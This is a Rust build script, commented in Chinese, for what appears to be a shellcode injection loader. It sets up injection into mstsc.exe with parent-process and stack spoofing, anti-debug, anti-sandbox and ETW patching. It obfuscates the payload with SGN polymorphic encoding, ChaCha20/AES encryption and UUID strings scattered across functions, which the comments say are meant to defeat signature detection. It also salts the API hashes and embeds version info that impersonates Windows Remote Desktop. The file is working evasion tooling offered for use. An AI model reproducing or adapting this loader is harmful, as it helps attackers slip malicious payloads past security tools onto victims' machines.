//! 编译期配置：读取 config.ini，生成 OUT_DIR/config.rs

use std::collections::HashMap;
use std::env;
use std::fs;
use std::path::PathBuf;

fn main() {
    println!("cargo:rerun-if-changed=config.ini");

    let manifest_dir = PathBuf::from(env::var("CARGO_MANIFEST_DIR").unwrap());
    let out_dir = PathBuf::from(env::var("OUT_DIR").unwrap());

    let ini = manifest_dir.join("config.ini");
    let raw = fs::read_to_string(&ini)
        .unwrap_or_else(|e| panic!("读取 {} 失败: {}", ini.display(), e));

    let mut kv: HashMap<String, String> = HashMap::new();
    for line in raw.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') || line.starts_with('[')
        {
            continue;
        }
        if let Some((k, v)) = line.split_once('=') {
            kv.insert(k.trim().to_lowercase(), v.trim().to_string());
        }
    }

    let text = |key: &str, default: &str| -> String {
        kv.get(key)
            .filter(|v| !v.is_empty())
            .cloned()
            .unwrap_or_else(|| default.to_string())
    };
    let flag = |key: &str, default: bool| -> bool {
        match kv.get(key).map(|v| v.to_lowercase()).as_deref() {
            Some("true") | Some("1") | Some("yes") | Some("on") => true,
            Some("false") | Some("0") | Some("no") | Some("off") => false,
            _ => default,
        }
    };

    let target = text("target", "mstsc.exe");
    let inject_mode = text("inject_mode", "spawn").to_lowercase();
    let attach_pick = text("attach_pick", "oldest").to_lowercase();
    if !matches!(inject_mode.as_str(), "spawn" | "attach" | "auto") {
        panic!(
            "inject_mode 只能是 spawn / attach / auto，当前 {}",
            inject_mode
        );
    }
    if !matches!(attach_pick.as_str(), "first" | "newest" | "oldest") {
        panic!("attach_pick 只能是 first / newest / oldest，当前 {}", attach_pick);
    }
    let payload = text("payload", "src/payload.bin");
    let dynamic_api = flag("dynamic_api", true);
    let anti_debug = flag("anti_debug", true);
    let anti_sandbox = flag("anti_sandbox", true);
    let ppid_spoof = flag("ppid_spoof", true);
    let ppid_parent = text("ppid_parent", "explorer.exe");
    let stack_spoof = flag("stack_spoof", true);

    let encrypt = flag("payload_encrypt", true);
    let etw_patch = flag("etw_patch", false);
    let write_method = text("write_method", "rtlfill").to_lowercase();
    let trigger_method = text("trigger_method", "hijack").to_lowercase();
    if !matches!(trigger_method.as_str(), "hijack" | "callback") {
        panic!(
            "trigger_method 只能是 hijack 或 callback，当前 {}",
            trigger_method
        );
    }
    if !matches!(write_method.as_str(), "rtlfill" | "section") {
        panic!(
            "write_method 只能是 rtlfill 或 section，当前 {}",
            write_method
        );
    }
    let cipher = text("payload_cipher", "chacha20").to_lowercase();
    let encoding = text("payload_encoding", "uuid").to_lowercase();
    let random_key = flag("payload_random_key", true);
    let use_sgn = flag("payload_sgn", true);
    let sgn_rounds = text("payload_sgn_rounds", "4")
        .parse::<u32>()
        .unwrap_or(4)
        .clamp(1, 20);

    if !matches!(cipher.as_str(), "chacha20" | "aes256") {
        panic!("payload_cipher 只能是 chacha20 或 aes256，当前 {}", cipher);
    }
    if !matches!(encoding.as_str(), "uuid" | "hex" | "raw" | "uuid_pool") {
        panic!(
            "payload_encoding 只能是 uuid / hex / raw / uuid_pool，当前 {}",
            encoding
        );
    }

    let payload_abs = manifest_dir.join(&payload);
    let raw_payload = fs::read(&payload_abs)
        .unwrap_or_else(|e| panic!("读取载荷 {} 失败: {}", payload_abs.display(), e));
    println!("cargo:rerun-if-changed={}", payload_abs.display());

    // ------------------------------------------------------------------
    // SGN 多态编码：打散 Metasploit/Marte 之类的载荷模板特征
    // ------------------------------------------------------------------

    let payload_bytes = if use_sgn {
        match run_sgn(&manifest_dir, &out_dir, &raw_payload, sgn_rounds) {
            Some(encoded) => {
                println!(
                    "cargo:warning=sgn 编码完成: {} -> {} 字节（{} 轮）",
                    raw_payload.len(),
                    encoded.len(),
                    sgn_rounds
                );
                encoded
            }
            None => {
                println!("cargo:warning=未找到 sgn.exe 或执行失败，跳过 SGN 编码");
                raw_payload.clone()
            }
        }
    } else {
        raw_payload.clone()
    };

    // ------------------------------------------------------------------
    // 载荷加密 / 混淆
    // ------------------------------------------------------------------

    let key: Vec<u8> = if random_key {
        random_bytes(32)
    } else {
        vec![0x41u8; 32]
    };
    let nonce = random_bytes(12);
    let sgn_used = use_sgn && raw_payload.len() != payload_bytes.len();
    let original_len = payload_bytes.len();

    let (ciphertext, key_len) = if encrypt {
        let ct = match cipher.as_str() {
            "aes256" => aes256_cbc(&payload_bytes, &key, &nonce[..16]),
            _ => chacha20(&payload_bytes, &key, &nonce),
        };
        (ct, if cipher == "aes256" { 32 } else { 32 })
    } else {
        (payload_bytes.clone(), 32)
    };

    // PAYLOAD_POOLS 是 &[&[&str]]：非 uuid_pool 模式包一层单元素数组，
    // 运行时 decode 仍然读 PAYLOAD_BLOB（扁平），只有 uuid_pool 走 pools
    let payload_literal = match encoding.as_str() {
        "uuid" => render_uuid(&ciphertext),
        "hex" => render_hex(&ciphertext),
        "uuid_pool" => render_uuid_pool(&manifest_dir, &ciphertext),
        _ => render_raw(&ciphertext),
    };
    let key_literal = render_bytes(&key[..key_len]);
    let nonce_literal = render_bytes(&nonce);

    // ------------------------------------------------------------------
    // 应用清单：requestedExecutionLevel
    // ------------------------------------------------------------------

    let require_admin = flag("require_admin", false);
    let level = if require_admin {
        "requireAdministrator"
    } else {
        "asInvoker"
    };
    // uiAccess 必须为 false，否则要求签名
    let manifest = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="{}" uiAccess="false"/>
      </requestedPrivileges>
    </security>
  </trustInfo>
  <compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1">
    <application>
      <supportedOS Id="{{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}}"/>
      <supportedOS Id="{{1f676c76-80e1-4239-95bb-83d0f6d0da78}}"/>
    </application>
  </compatibility>
</assembly>
"#,
        level
    );
    let manifest_path = out_dir.join("app.manifest");
    fs::write(&manifest_path, &manifest).expect("写 manifest 失败");

    // ------------------------------------------------------------------
    // 版本资源 + 清单
    //
    // 拆成两个 .rc：windres 解析「VERSIONINFO 块 + RT_MANIFEST」放在同一文件时
    // 会报语法错误（MSVC 的 rc.exe 没问题），拆开就都能编译。
    // ------------------------------------------------------------------

    let version_rc = out_dir.join("version.rc");
    let manifest_rc = out_dir.join("manifest.rc");
    fs::write(
        &version_rc,
        r#"1 VERSIONINFO
FILEVERSION 1,0,0,0
PRODUCTVERSION 1,0,0,0
FILEOS 0x40004
FILETYPE 0x1
BEGIN
  BLOCK "StringFileInfo"
  BEGIN
    BLOCK "040904b0"
    BEGIN
      VALUE "FileDescription", "Windows Remote Desktop Configuration Helper\0"
      VALUE "FileVersion", "1.0.0.0\0"
      VALUE "InternalName", "mstsc\0"
      VALUE "OriginalFilename", "mstsc.exe\0"
      VALUE "ProductName", "Windows Remote Desktop\0"
      VALUE "ProductVersion", "1.0.0.0\0"
    END
  END
  BLOCK "VarFileInfo"
  BEGIN
    VALUE "Translation", 0x409, 1200
  END
END
"#,
    )
    .expect("写版本资源脚本失败");
    fs::write(&manifest_rc, "1 24 \"app.manifest\"\n").expect("写清单资源脚本失败");


    // 资源嵌入：
    //   MSVC —— rc.exe 编译成 .res，直接链进 exe
    //   GNU  —— windres 编译成 COFF 对象再链。
    //           windres 默认调用 gcc 做 C 预处理，会把 .rc 当 C 源码处理而失败；
    //           用 --preprocessor=cat 透传即可正常编译。
    // 清单（RT_MANIFEST）必须嵌进去，否则 require_admin 不生效。
    let target_env = env::var("CARGO_CFG_TARGET_ENV").unwrap_or_default();
    if target_env == "gnu" {
        match find_windres() {
            Some(windres) => {
                // 切到 out_dir 当工作目录：windres 处理不了含中文的绝对路径
                for (input, output) in
                    [("version.rc", "version_res.o"), ("manifest.rc", "manifest_res.o")]
                {
                    let ok = std::process::Command::new(&windres)
                        .current_dir(&out_dir)
                        .arg("-i")
                        .arg(input)
                        .arg("-o")
                        .arg(output)
                        .arg("--preprocessor=cat")
                        .status()
                        .map(|s| s.success())
                        .unwrap_or(false);
                    if ok {
                        println!("cargo:rustc-link-arg-bins={}", out_dir.join(output).display());
                    } else {
                        println!("cargo:warning=windres 编译 {} 失败", input);
                    }
                }
            }
            None => println!("cargo:warning=未找到 windres，清单/版本信息未嵌入"),
        }
    } else if let Some(rc) = find_rc() {
        for (input, output) in [(&version_rc, "version.res"), (&manifest_rc, "manifest.res")] {
            let res = out_dir.join(output);
            let ok = std::process::Command::new(&rc)
                .arg("/nologo")
                .arg("/fo")
                .arg(&res)
                .arg(input)
                .status()
                .map(|s| s.success())
                .unwrap_or(false);
            if ok {
                println!("cargo:rustc-link-arg-bins={}", res.display());
            } else {
                println!("cargo:warning=rc.exe 编译 {} 失败", input.display());
            }
        }
    } else {
        println!("cargo:warning=未找到 rc.exe，清单/版本信息未嵌入");
    }

    // ------------------------------------------------------------------
    // 生成 config.rs
    // ------------------------------------------------------------------

    // 每次构建随机一个盐，混入 API 名的哈希，避免出现固定的 ror13 常量。
    let hash_salt: u32 = {
        use std::time::{SystemTime, UNIX_EPOCH};
        let t = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0x9E37_79B9_7F4A_7C15);
        let mut x = t ^ ((std::process::id() as u64) << 32) ^ 0xD1B5_4A32_D192_ED03;
        x ^= x >> 33;
        x = x.wrapping_mul(0xFF51_AFD7_ED55_8CCD);
        x ^= x >> 33;
        x as u32
    };

    let generated = format!(
        r#"// 由 build.rs 根据 config.ini 生成，请勿手动修改

// API 名哈希用的随机盐（每次 build.rs 执行都不同）
pub const HASH_SALT: u32 = 0x{hash_salt:08X};

pub const TARGET: &str = {target:?};
pub const INJECT_MODE: &str = {inject_mode:?};
pub const ATTACH_PICK: &str = {attach_pick:?};

pub const DYNAMIC_API: bool = {dynamic_api};
pub const ANTI_DEBUG: bool = {anti_debug};
pub const ANTI_SANDBOX: bool = {anti_sandbox};
pub const PPID_SPOOF: bool = {ppid_spoof};
pub const PPID_PARENT: &str = {ppid_parent:?};
pub const STACK_SPOOF: bool = {stack_spoof};

// 载荷：{encoding} 编码 / {cipher} 加密
pub const PAYLOAD_ENCRYPTED: bool = {encrypt};
pub const PAYLOAD_CIPHER: &str = {cipher:?};
pub const PAYLOAD_ENCODING: &str = {encoding:?};
pub const PAYLOAD_LEN: usize = {original_len};
pub const PAYLOAD_SGN: bool = {sgn_used};
pub const WRITE_METHOD: &str = {write_method:?};
pub const TRIGGER_METHOD: &str = {trigger_method:?};
pub const ETW_PATCH: bool = {etw_patch};
pub const PAYLOAD_KEY: &[u8] = &{key_literal};
pub const PAYLOAD_NONCE: &[u8] = &{nonce_literal};
{blob_decl}
"#,
        target = target,
        inject_mode = inject_mode,
        attach_pick = attach_pick,
        dynamic_api = dynamic_api,
        anti_debug = anti_debug,
        anti_sandbox = anti_sandbox,
        ppid_spoof = ppid_spoof,
        ppid_parent = ppid_parent,
        stack_spoof = stack_spoof,
        encrypt = encrypt,
        cipher = cipher,
        encoding = encoding,
        original_len = original_len,
        sgn_used = sgn_used,
        write_method = write_method,
        trigger_method = trigger_method,
        etw_patch = etw_patch,
        key_literal = key_literal,
        nonce_literal = nonce_literal,
        blob_decl = if encoding == "uuid_pool" {
            // 先给一个空 PAYLOAD_BLOB 占位（payload.rs 会引用它），
            // 再接上展开的函数和 PAYLOAD_GROUPS 表
            format!("pub const PAYLOAD_BLOB: &[&str] = &[];
{}", payload_literal)
        } else {
            // 非 uuid_pool 模式也要有 PAYLOAD_GROUPS，否则 payload.rs 编译不过
            format!(
                "pub const PAYLOAD_BLOB: &[&str] = {};
pub const PAYLOAD_GROUPS: &[fn() -> &'static [&'static str]] = &[];",
                payload_literal
            )
        },
    );

    fs::write(out_dir.join("config.rs"), generated).expect("写 config.rs 失败");
}

// ---------------------------------------------------------------------------
// 载荷编码
// ---------------------------------------------------------------------------

/// 原始字节数组（真正的 u8 数组，供 key / nonce 使用）
fn render_bytes(bytes: &[u8]) -> String {
    let mut out = String::from("[\n");
    for chunk in bytes.chunks(16) {
        out.push_str("    ");
        for byte in chunk {
            out.push_str(&format!("0x{:02X}, ", byte));
        }
        out.push('\n');
    }
    out.push(']');
    out
}

/// 原始载荷的字符串数组表示（供 raw 编码使用）
fn render_raw(bytes: &[u8]) -> String {
    let mut out = String::from("&[\n");
    for chunk in bytes.chunks(16) {
        out.push_str("    \"");
        for byte in chunk {
            out.push_str(&format!("{:02X}", byte));
        }
        out.push_str("\",\n");
    }
    out.push(']');
    out
}

/// 十六进制字符串
fn render_hex(bytes: &[u8]) -> String {
    let mut out = String::from("&[\n    \"");
    for byte in bytes {
        out.push_str(&format!("{:02x}", byte));
    }
    out.push_str("\",\n]");
    out
}

/// UUID 字符串：每 16 字节编码成一个标准 UUID 文本

/// uuid_pool：把载荷 UUID 藏进多个函数体内
///
/// 与「常量数组」的区别：
///   常量数组在二进制里是一整块连续数据，容易被"长串 GUID"规则命中。
///   函数体里的字符串字面量虽然也在 .rdata，但**每个函数的静态数据之间
///   会被其他函数的字符串、函数指针表、错误消息等隔开**，物理上不再连成一片。
///
/// 设计：
///   - 每个 __uuid_seed_* 函数体内有一个静态 ITEMS，只放 1~3 个载荷 UUID
///   - 噪声 GUID 不放静态区，改为**运行时从固定模板生成**（不占 .rdata，
///     也就不会把载荷 UUID 连成块）
///   - 函数返回自己的载荷 UUID 切片
///
/// 组数 = ceil(载荷UUID数 / 3)，载荷变长时自动增加函数数量。
fn render_uuid_pool(manifest_dir: &PathBuf, bytes: &[u8]) -> String {
    let _ = manifest_dir;
    let mut payload_uuids: Vec<String> = Vec::new();
    for chunk in bytes.chunks(16) {
        let mut block = [0u8; 16];
        block[..chunk.len()].copy_from_slice(chunk);
        payload_uuids.push(uuid_text(&block));
    }
    let payload_count = payload_uuids.len();

    let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
    for &b in bytes {
        seed = seed.rotate_left(5) ^ (b as u64);
    }
    let mut next_rand = move || {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed
    };

    let group_count = ((payload_count + 2) / 3).max(1);

    let mut per_group: Vec<usize> = Vec::with_capacity(group_count);
    let mut remaining = payload_count;
    for g in 0..group_count {
        let left = group_count - g;
        if g == group_count - 1 {
            per_group.push(remaining);
            break;
        }
        let max_now = 3.min(remaining.saturating_sub(left - 1));
        let min_now = 1.min(max_now);
        let pick = if max_now > min_now {
            min_now + (next_rand() as usize % (max_now - min_now + 1))
        } else {
            max_now
        };
        per_group.push(pick);
        remaining = remaining.saturating_sub(pick);
    }

    let mut funcs = String::new();
    let mut names: Vec<String> = Vec::new();
    let mut cursor = 0usize;

    for count in per_group.iter() {
        let mut h: u64 = 0xcbf2_9ce4_8422_2325;
        for k in cursor..(cursor + *count).min(payload_count) {
            for b in payload_uuids[k].bytes() {
                h ^= b as u64;
                h = h.wrapping_mul(0x0100_0000_01b3);
            }
        }
        let name = format!("__uuid_seed_{:016x}", h);
        names.push(name.clone());

        funcs.push_str(&format!("fn {}() -> &'static [&'static str] {{
", name));
        funcs.push_str("    static ITEMS: &[&str] = &[
");
        for _ in 0..*count {
            if cursor >= payload_count {
                break;
            }
            funcs.push_str(&format!("        \"{}\",
", payload_uuids[cursor]));
            cursor += 1;
        }
        funcs.push_str("    ];
");
        funcs.push_str("    ITEMS
");
        funcs.push_str("}

");
    }

    let mut table = String::from("pub const PAYLOAD_GROUPS: &[fn() -> &'static [&'static str]] = &[
");
    for n in &names {
        table.push_str(&format!("    {} as fn() -> &'static [&'static str],
", n));
    }
    table.push_str("];
");

    format!("{}{}", funcs, table)
}

fn render_uuid(bytes: &[u8]) -> String {
    let mut out = String::from("&[\n");
    for chunk in bytes.chunks(16) {
        let mut block = [0u8; 16];
        block[..chunk.len()].copy_from_slice(chunk);
        out.push_str(&format!("    \"{}\",\n", uuid_text(&block)));
    }
    out.push(']');
    out
}

/// 把 16 字节渲染成 8-4-4-4-12 的形式。
///
/// 注意：绝不能为了“让 UUID 看起来合规”去改 version/variant 位，
/// 那会直接破坏载荷数据（踩过这个坑，解密后字节对不上）。
fn uuid_text(block: &[u8; 16]) -> String {
    let hex: String = block.iter().map(|x| format!("{:02X}", x)).collect();
    format!(
        "{}-{}-{}-{}-{}",
        &hex[0..8],
        &hex[8..12],
        &hex[12..16],
        &hex[16..20],
        &hex[20..32]
    )
}

// ---------------------------------------------------------------------------
// 加密实现（build 期在宿主机执行）
// ---------------------------------------------------------------------------

fn random_bytes(n: usize) -> Vec<u8> {
    use std::collections::hash_map::RandomState;
    use std::hash::{BuildHasher, Hasher};
    use std::time::{SystemTime, UNIX_EPOCH};

    let mut out = Vec::with_capacity(n);
    let mut counter = 0u64;
    while out.len() < n {
        let mut state = RandomState::new().build_hasher();
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0);
        state.write_u64(nanos);
        state.write_u64(std::process::id() as u64);
        state.write_u64(counter);
        state.write_u64(out.len() as u64);
        let value = state.finish();
        out.extend_from_slice(&value.to_le_bytes());
        counter += 1;
    }
    out.truncate(n);
    out
}

/// ChaCha20（RFC 7539），用于载荷加密
fn chacha20(data: &[u8], key: &[u8], nonce: &[u8]) -> Vec<u8> {
    let mut key_block = [0u8; 32];
    key_block[..key.len().min(32)].copy_from_slice(&key[..key.len().min(32)]);
    let mut nonce_block = [0u8; 12];
    nonce_block[..nonce.len().min(12)].copy_from_slice(&nonce[..nonce.len().min(12)]);

    let mut out = Vec::with_capacity(data.len());
    let mut counter: u32 = 0;
    for chunk in data.chunks(64) {
        let keystream = chacha_block(&key_block, &nonce_block, counter);
        for (i, byte) in chunk.iter().enumerate() {
            out.push(byte ^ keystream[i]);
        }
        counter = counter.wrapping_add(1);
    }
    out
}

fn chacha_block(key: &[u8; 32], nonce: &[u8; 12], counter: u32) -> [u8; 64] {
    let mut state = [0u32; 16];
    state[0] = 0x6170_7865;
    state[1] = 0x3320_646e;
    state[2] = 0x7962_2d32;
    state[3] = 0x6b20_6574;
    for i in 0..8 {
        state[4 + i] = u32::from_le_bytes([
            key[i * 4],
            key[i * 4 + 1],
            key[i * 4 + 2],
            key[i * 4 + 3],
        ]);
    }
    state[12] = counter;
    for i in 0..3 {
        state[13 + i] = u32::from_le_bytes([
            nonce[i * 4],
            nonce[i * 4 + 1],
            nonce[i * 4 + 2],
            nonce[i * 4 + 3],
        ]);
    }

    let mut working = state;
    for _ in 0..10 {
        quarter_round(&mut working, 0, 4, 8, 12);
        quarter_round(&mut working, 1, 5, 9, 13);
        quarter_round(&mut working, 2, 6, 10, 14);
        quarter_round(&mut working, 3, 7, 11, 15);
        quarter_round(&mut working, 0, 5, 10, 15);
        quarter_round(&mut working, 1, 6, 11, 12);
        quarter_round(&mut working, 2, 7, 8, 13);
        quarter_round(&mut working, 3, 4, 9, 14);
    }

    let mut out = [0u8; 64];
    for i in 0..16 {
        let value = working[i].wrapping_add(state[i]);
        out[i * 4..i * 4 + 4].copy_from_slice(&value.to_le_bytes());
    }
    out
}

fn quarter_round(state: &mut [u32; 16], a: usize, b: usize, c: usize, d: usize) {
    state[a] = state[a].wrapping_add(state[b]);
    state[d] ^= state[a];
    state[d] = state[d].rotate_left(16);
    state[c] = state[c].wrapping_add(state[d]);
    state[b] ^= state[c];
    state[b] = state[b].rotate_left(12);
    state[a] = state[a].wrapping_add(state[b]);
    state[d] ^= state[a];
    state[d] = state[d].rotate_left(8);
    state[c] = state[c].wrapping_add(state[d]);
    state[b] ^= state[c];
    state[b] = state[b].rotate_left(7);
}

/// AES-256-CBC（仅加密方向，PKCS#7 填充）
fn aes256_cbc(data: &[u8], key: &[u8], iv: &[u8]) -> Vec<u8> {
    let mut key_block = [0u8; 32];
    key_block[..key.len().min(32)].copy_from_slice(&key[..key.len().min(32)]);
    let mut iv_block = [0u8; 16];
    iv_block[..iv.len().min(16)].copy_from_slice(&iv[..iv.len().min(16)]);

    // PKCS#7
    let pad = 16 - (data.len() % 16);
    let mut padded = data.to_vec();
    padded.extend(std::iter::repeat(pad as u8).take(pad));

    let round_keys = aes_expand_key(&key_block);
    let mut previous = iv_block;
    let mut out = Vec::with_capacity(padded.len());
    for chunk in padded.chunks(16) {
        let mut block = [0u8; 16];
        for i in 0..16 {
            block[i] = chunk[i] ^ previous[i];
        }
        let encrypted = aes_encrypt_block(&block, &round_keys);
        out.extend_from_slice(&encrypted);
        previous = encrypted;
    }
    out
}

fn aes_expand_key(key: &[u8; 32]) -> [[u8; 16]; 15] {
    // AES-256：Nk=8, Nr=14，共 15 组轮密钥
    let mut words = [[0u8; 4]; 60];
    for i in 0..8 {
        words[i].copy_from_slice(&key[i * 4..i * 4 + 4]);
    }
    let mut rcon = 1u8;
    for i in 8..60 {
        let mut temp = words[i - 1];
        if i % 8 == 0 {
            temp = [
                SBOX[temp[1] as usize] ^ rcon,
                SBOX[temp[2] as usize],
                SBOX[temp[3] as usize],
                SBOX[temp[0] as usize],
            ];
            rcon = xtime(rcon);
        } else if i % 8 == 4 {
            temp = [
                SBOX[temp[0] as usize],
                SBOX[temp[1] as usize],
                SBOX[temp[2] as usize],
                SBOX[temp[3] as usize],
            ];
        }
        for j in 0..4 {
            words[i][j] = words[i - 8][j] ^ temp[j];
        }
    }

    let mut round_keys = [[0u8; 16]; 15];
    for round in 0..15 {
        for word in 0..4 {
            round_keys[round][word * 4..word * 4 + 4]
                .copy_from_slice(&words[round * 4 + word]);
        }
    }
    round_keys
}

fn aes_encrypt_block(block: &[u8; 16], round_keys: &[[u8; 16]; 15]) -> [u8; 16] {
    let mut state = *block;
    add_round_key(&mut state, &round_keys[0]);
    for round in 1..14 {
        sub_bytes(&mut state);
        shift_rows(&mut state);
        mix_columns(&mut state);
        add_round_key(&mut state, &round_keys[round]);
    }
    sub_bytes(&mut state);
    shift_rows(&mut state);
    add_round_key(&mut state, &round_keys[14]);
    state
}

fn add_round_key(state: &mut [u8; 16], key: &[u8; 16]) {
    for i in 0..16 {
        state[i] ^= key[i];
    }
}

fn sub_bytes(state: &mut [u8; 16]) {
    for byte in state.iter_mut() {
        *byte = SBOX[*byte as usize];
    }
}

fn shift_rows(state: &mut [u8; 16]) {
    let copy = *state;
    // 按行处理：state[r + 4*c]
    for row in 1..4 {
        for column in 0..4 {
            state[row + 4 * column] = copy[row + 4 * ((column + row) % 4)];
        }
    }
}

fn mix_columns(state: &mut [u8; 16]) {
    for column in 0..4 {
        let i = column * 4;
        let a = [state[i], state[i + 1], state[i + 2], state[i + 3]];
        state[i] = xtime(a[0]) ^ (xtime(a[1]) ^ a[1]) ^ a[2] ^ a[3];
        state[i + 1] = a[0] ^ xtime(a[1]) ^ (xtime(a[2]) ^ a[2]) ^ a[3];
        state[i + 2] = a[0] ^ a[1] ^ xtime(a[2]) ^ (xtime(a[3]) ^ a[3]);
        state[i + 3] = (xtime(a[0]) ^ a[0]) ^ a[1] ^ a[2] ^ xtime(a[3]);
    }
}

fn xtime(value: u8) -> u8 {
    (value << 1) ^ if value & 0x80 != 0 { 0x1b } else { 0 }
}

#[rustfmt::skip]
const SBOX: [u8; 256] = [
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16,
];

// ---------------------------------------------------------------------------
// SGN
// ---------------------------------------------------------------------------

/// 调用项目根目录的 sgn.exe 对载荷做多态编码。
/// 找不到工具或执行失败返回 None，由调用方回退到原始载荷。
fn run_sgn(manifest_dir: &PathBuf, out_dir: &PathBuf, payload: &[u8], rounds: u32) -> Option<Vec<u8>> {
    let sgn = manifest_dir.join("sgn.exe");
    if !sgn.is_file() {
        return None;
    }

    let input = out_dir.join("sgn_input.bin");
    let output = out_dir.join("sgn_output.bin");
    fs::write(&input, payload).ok()?;
    let _ = fs::remove_file(&output);

    let status = std::process::Command::new(&sgn)
        .arg("-i")
        .arg(&input)
        .arg("-o")
        .arg(&output)
        .arg("-a")
        .arg("64")
        .arg("-c")
        .arg(rounds.to_string())
        .output()
        .ok()?;

    if !status.status.success() {
        return None;
    }
    fs::read(&output).ok()
}

fn find_windres() -> Option<PathBuf> {
    // 优先用 MSYS2 目录里的，避免 PATH 里找到不兼容的版本
    for fixed in [
        r"C:\msys64\mingw64\bin\windres.exe",
        r"C:\msys64\ucrt64\bin\windres.exe",
        r"C:\msys64\clang64\bin\windres.exe",
    ] {
        let candidate = PathBuf::from(fixed);
        if candidate.is_file() {
            return Some(candidate);
        }
    }
    if let Ok(paths) = env::var("PATH") {
        for dir in env::split_paths(&paths) {
            let candidate = dir.join("windres.exe");
            if candidate.is_file() {
                return Some(candidate);
            }
        }
    }
    None
}

fn find_rc() -> Option<PathBuf> {
    if let Ok(paths) = env::var("PATH") {
        for dir in env::split_paths(&paths) {
            let candidate = dir.join("rc.exe");
            if candidate.is_file() {
                return Some(candidate);
            }
        }
    }
    let kits = PathBuf::from(r"C:\Program Files (x86)\Windows Kits\10\bin");
    if let Ok(entries) = fs::read_dir(&kits) {
        let mut versions: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
        versions.sort();
        for version in versions.iter().rev() {
            for arch in ["x64", "x86"] {
                let candidate = version.join(arch).join("rc.exe");
                if candidate.is_file() {
                    return Some(candidate);
                }
            }
        }
    }
    None
}
